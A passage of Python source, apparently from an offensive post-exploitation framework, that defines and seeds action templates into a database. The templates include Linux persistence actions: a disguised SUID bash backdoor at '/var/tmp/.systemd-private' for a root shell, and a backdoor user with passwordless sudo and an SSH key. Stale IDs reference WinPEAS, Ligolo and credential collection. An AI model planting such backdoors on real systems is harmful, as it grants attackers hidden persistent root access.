        "description": "Create a SUID bash copy for privilege escalation (requires root)",
        "command_type": "python_module",
        "command": "linux_persistence.run_linux_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 6,
        "parameters": json.dumps([
            {
                "name": "backdoor_path",
                "label": "Backdoor Path",
                "type": "text",
                "default": "/var/tmp/.systemd-private",
                "hint": "Run with -p flag for root shell",
            },
        ]),
    },
    {
        "id": "linux-persist-backdoor-user",
        "name": "Create Backdoor User",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Create a user with NOPASSWD sudo and optional SSH key (requires root)",
        "command_type": "python_module",
        "command": "linux_persistence.run_linux_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 7,
        "parameters": json.dumps([
            {"name": "username", "label": "Username", "type": "text", "default": "svc_acc"},
            {"name": "ssh_key", "label": "SSH Public Key (optional)", "type": "textarea", "default": ""},
        ]),
    },
]

# IDs of actions that have been removed or renamed — cleaned up on seed
_STALE_BUILTIN_IDS = [
    "win-collect-ps-history",
    "win-collect-env",
    "win-collect-files",
    "win-collect-root",
    "win-collect-winpeas",
    "win-callback",
    "linux-collect-history",
    "linux-collect-env",
    # v2: WinPEAS and Ligolo reworked with exec_method/filepath params
    "win-discover-winpeas",
    "win-persist-ligolo",
    # v3: WinPEAS split fileanalysis into separate flag, updated defaults
    "win-privesc-winpeas",
    # v4: WinPEAS splits windowscreds into separate in-process run
    "win-discover-winpeas-v3",
    "win-privesc-winpeas-v3",
]


def seed_default_actions():
    """Insert default action templates if they don't already exist.

    Also removes stale built-in actions that have been renamed or deleted.
    """
    db = get_db()

    # Clean up stale built-in actions
    for stale_id in _STALE_BUILTIN_IDS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ? AND is_builtin = 1",
            (stale_id,),
        ).fetchone()
        if existing:
            execute_write("DELETE FROM action_templates WHERE id = ?", (stale_id,))
            logger.info(f"Removed stale built-in action: {stale_id}")

    # Update existing built-in actions to match current definitions
    for action in DEFAULT_ACTIONS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ? AND is_builtin = 1",
            (action["id"],),
        ).fetchone()
        if existing:
            execute_write(
                "UPDATE action_templates SET name=?, group_name=?, platform=?, description=?, "
                "command_type=?, command=?, arguments=?, requires_admin=?, parameters=?, sort_order=? "
                "WHERE id=? AND is_builtin=1",
                (
                    action["name"],
                    action["group_name"],
                    action["platform"],
                    action["description"],
                    action["command_type"],
                    action["command"],
                    action["arguments"],
                    action["requires_admin"],
                    action["parameters"],
                    action.get("sort_order", 100),
                    action["id"],
                ),
            )

    inserted = 0
    for action in DEFAULT_ACTIONS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ?", (action["id"],)
        ).fetchone()
        if not existing:
            execute_write(
                "INSERT INTO action_templates (id, name, group_name, platform, description, "
                "command_type, command, arguments, requires_admin, parameters, sort_order, is_builtin) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1)",
                (
                    action["id"],
                    action["name"],
                    action["group_name"],
                    action["platform"],
                    action["description"],
                    action["command_type"],
                    action["command"],
                    action["arguments"],
                    action["requires_admin"],
                    action["parameters"],
                    action.get("sort_order", 100),
                ),
            )
            inserted += 1
    if inserted:
        logger.info(f"Seeded {inserted} default action templates")
